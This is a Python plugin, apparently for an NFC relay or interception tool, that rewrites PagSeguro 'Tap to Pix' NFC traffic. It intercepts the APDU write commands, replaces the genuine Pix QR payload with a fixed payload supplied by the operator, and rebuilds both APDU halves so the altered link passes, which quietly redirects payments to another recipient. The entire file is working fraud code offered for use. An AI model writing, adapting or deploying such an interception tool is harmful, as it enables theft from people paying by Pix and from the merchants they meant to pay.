# plugins/mod_pixpatch.py
# Substitui o Pix completo entre qr= e o final, com um payload fixo que já inclui o CRC correto
# Código criado por Penegui - Davi Mikael @penegui
# 18-06-2025
# https://penegui.com

from typing import Callable, Dict, Union, List
from urllib.parse import quote, unquote

# Prefixo usado em links NFC Tap to Pix
PREFIXO_QR = b"pix://BR.COM.PAGSEGURO?qr="

# Payload fixo, já com CRC final (6304XXXX)
NOVO_PAYLOAD_PIX = (
    "Coloque aqui o Payload do seu qr"
)

def handle_data(
    log: Callable[[str], None],
    data: bytes,
    state: Dict
) -> Union[bytes, List[bytes]]:
    pos = data.find(b"\x00\xD6")
    if pos < 0 or len(data) < pos + 5:
        return data

    head = data[:pos]
    apdu = bytearray(data[pos:])
    if len(apdu) < 5 or apdu[1] != 0xD6:
        return data

    cla, ins, p1, p2, lc = apdu[:5]
    payload = apdu[5:5 + lc]
    tail = apdu[5 + lc:]

    log(f"[DEBUG] APDU recebida: CLA={cla:02X}, INS={ins:02X}, P1={p1:02X}, P2={p2:02X}, Lc={lc}")

    if (p1, p2) == (0x00, 0x00):
        log(f"[DEBUG] Payload bruto 1ª metade (ascii): {payload.decode('utf-8', errors='replace')}")
        prefixo_binario = payload[:payload.find(b"pix://")]

        novo_percent_encoded = quote(NOVO_PAYLOAD_PIX, safe="")
        novo_completo = prefixo_binario + PREFIXO_QR + novo_percent_encoded.encode("ascii")

        log(f"[DEBUG] Payload fixo percent-encoded: {novo_percent_encoded}")
        log(f"[DEBUG] Payload total em bytes (hex): {novo_completo.hex()}")

        state["novo_pix_bytes"] = novo_completo
        state["len1"] = len(payload)

        patched = novo_completo[:len(payload)]
        log(f"[DEBUG] Substituindo primeira metade (hex): {patched.hex()}")
        return head + apdu[:5] + patched + tail

    # -------- SEGUNDA METADE --------
    if (p1, p2) == (0x00, 0xFA) and "novo_pix_bytes" in state:
        novo  = state.pop("novo_pix_bytes")
        len1  = state.pop("len1")

        # Resto real (sem padding)
        patched2 = novo[len1:]
        if len(patched2) > 255:
            log("[WARN] patched2 > 255; truncado.")
            patched2 = patched2[:255]

        new_lc = len(patched2)
        log(f"[DEBUG] patched2 real len={new_lc}")
        log(f"[DEBUG] patched2 final (hex): {patched2.hex()}")
        log(f"[DEBUG] patched2 final (ascii): {patched2.decode('ascii', errors='replace')}")

        # ----- tail original, após os dados -----
        tail_offset = 5 + lc          # 'lc' é o original da APDU recebida
        new_tail = apdu[tail_offset:] # pode ser vazio em UPDATE BINARY

        # ----- monta nova APDU -----
        nova_apdu = bytearray()
        nova_apdu += apdu[:3]         # CLA INS P1
        nova_apdu.append(p2)          # P2 = 0xFA
        nova_apdu.append(new_lc)      # Lc com tamanho real
        nova_apdu += patched2         # dados
        nova_apdu += new_tail         # tail (se existir)

        log(f"[DEBUG] APDU reconstruída len={len(nova_apdu)}  Lc_set={new_lc}")
        log(
            f"[DEBUG] APDU reconstruída len={len(nova_apdu)} "
            f"Lc_set={new_lc} hex={nova_apdu.hex()}"
        )
        return head + nova_apdu

    return data
